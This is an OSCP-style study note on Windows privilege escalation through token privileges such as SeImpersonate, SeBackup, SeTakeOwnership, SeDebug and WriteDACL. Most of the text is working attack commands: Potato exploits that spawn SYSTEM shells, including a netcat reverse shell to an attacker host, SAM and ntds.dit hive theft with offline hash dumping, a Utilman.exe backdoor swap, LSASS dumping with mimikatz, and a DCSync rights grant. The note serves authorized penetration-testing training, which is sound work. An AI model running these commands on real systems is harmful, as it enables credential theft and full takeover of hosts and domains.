---
title: Token privilege abuse
description: Turn an enabled Se* token privilege (SeImpersonate, SeBackup, SeTakeOwnership,
  SeDebug, WriteDACL, SeLoadDriver) into SYSTEM or an offline hash dump.
tags:
  - oscp
  - techniques
  - windows
  - privilege-escalation
  - tokens
  - potato
---

# Token privilege abuse

[[OSCP/05-Windows-Escalation/README|Phase guide]] · [[OSCP/05-Windows-Escalation/Windows-Privilege-Escalation|Privesc overview]] · find them with `whoami /priv` in [[OSCP/05-Windows-Escalation/Windows-Enumeration|enumeration]]

`whoami /priv` is often the fastest win on Windows. A privilege shown as *Disabled* is still present in the token and can be enabled — it is not a dead end. Map each enabled `Se*` privilege to its abuse:

| Token privilege | Grants | Technique |
|-----------------|--------|-----------|
| `SeImpersonate` / `SeAssignPrimaryToken` | Impersonate a caller's token | Potato suite -> SYSTEM |
| `SeBackup` / `SeRestore` | Read/write any file, bypassing ACLs | Copy SAM+SYSTEM or `ntds.dit`, dump offline |
| `SeTakeOwnership` | Take ownership of any object | Own `Utilman.exe` -> SYSTEM shell at logon |
| `SeDebug` | Open any process | Dump LSASS or inject into a SYSTEM process |
| `WriteDACL` on an object | Rewrite an object's ACL | Grant yourself rights, then abuse them |
| `SeLoadDriver` | Load kernel drivers | Load a vulnerable signed driver -> kernel code exec |
| `SeManageVolume` | Volume maintenance | Arbitrary file write -> DLL hijack to SYSTEM |

Full catalogue and single-privilege recipes: [Priv2Admin](https://github.com/gtworek/Priv2Admin).

## SeImpersonate / SeAssignPrimaryToken -> SYSTEM (Potato suite)

Service accounts (IIS `apppool`, MSSQL) almost always hold `SeImpersonate` — this is the top web/DB-shell escalation.

```cmd
PrintSpoofer64.exe -i -c cmd                                         # interactive SYSTEM shell
PrintSpoofer64.exe -c "C:\temp\rev.exe"                             # run a payload as SYSTEM
GodPotato-NET4.exe -cmd "cmd /c whoami"                            # broad .NET coverage when PrintSpoofer fails
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"   # CLSID-based fallback
RogueWinRM.exe -p "C:\nc64.exe" -a "-e cmd.exe <LHOST> <LPORT>"    # when WinRM (5985) is free
```

## SeBackup / SeRestore

Backup semantics bypass file ACLs — copy locked hives/files and dump offline:

```cmd
reg save HKLM\SAM    C:\temp\SAM                # SAM hive
reg save HKLM\SYSTEM C:\temp\SYSTEM            # SYSTEM hive (boot key)
robocopy /b C:\Windows\NTDS C:\temp ntds.dit   # backup mode copies the locked ntds.dit (on a DC)
```

```bash
secretsdump.py -sam SAM -system SYSTEM LOCAL                 # local accounts
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL          # domain hashes (DC)
```

Volume-shadow alternative for `ntds.dit`: `vssadmin create shadow /for=C:` or `diskshadow /s script.txt`, then copy from the shadow device path. Hashes feed [[OSCP/05-Windows-Escalation/Credential-Harvesting|credential harvesting]].

## SeTakeOwnership -> SYSTEM shell at logon

```cmd
takeown /f C:\Windows\System32\Utilman.exe                   # take ownership
icacls C:\Windows\System32\Utilman.exe /grant <user>:F       # grant yourself full control
copy /y C:\Windows\System32\cmd.exe C:\Windows\System32\Utilman.exe   # swap in cmd.exe
# at the lock screen press Win+U -> SYSTEM cmd   (sethc.exe + 5x Shift also works)
```

## SeDebug -> dump LSASS

```cmd
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

Parse with mimikatz (`sekurlsa::minidump` then `sekurlsa::logonpasswords`) — see [[OSCP/05-Windows-Escalation/Credential-Harvesting#Dump LSASS (live secrets)|LSASS dumping]].

## WriteDACL -> grant yourself rights

```powershell
$p = ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force
$c = New-Object System.Management.Automation.PSCredential('<DOMAIN>\<USERNAME>', $p)
Add-ObjectACL -PrincipalIdentity <USERNAME> -Credential $c -Rights DCSync   # e.g. grant DCSync on the domain object
```

Domain-object ACL abuse continues in [[OSCP/06-Active-Directory/02-AD-Identity-and-ACL-Abuse|AD identity and ACL abuse]].

## Proof

Confirm the resulting identity (`whoami` as SYSTEM, or hashes dumped) and record cleanup. An enabled privilege alone is not proof — show the outcome.
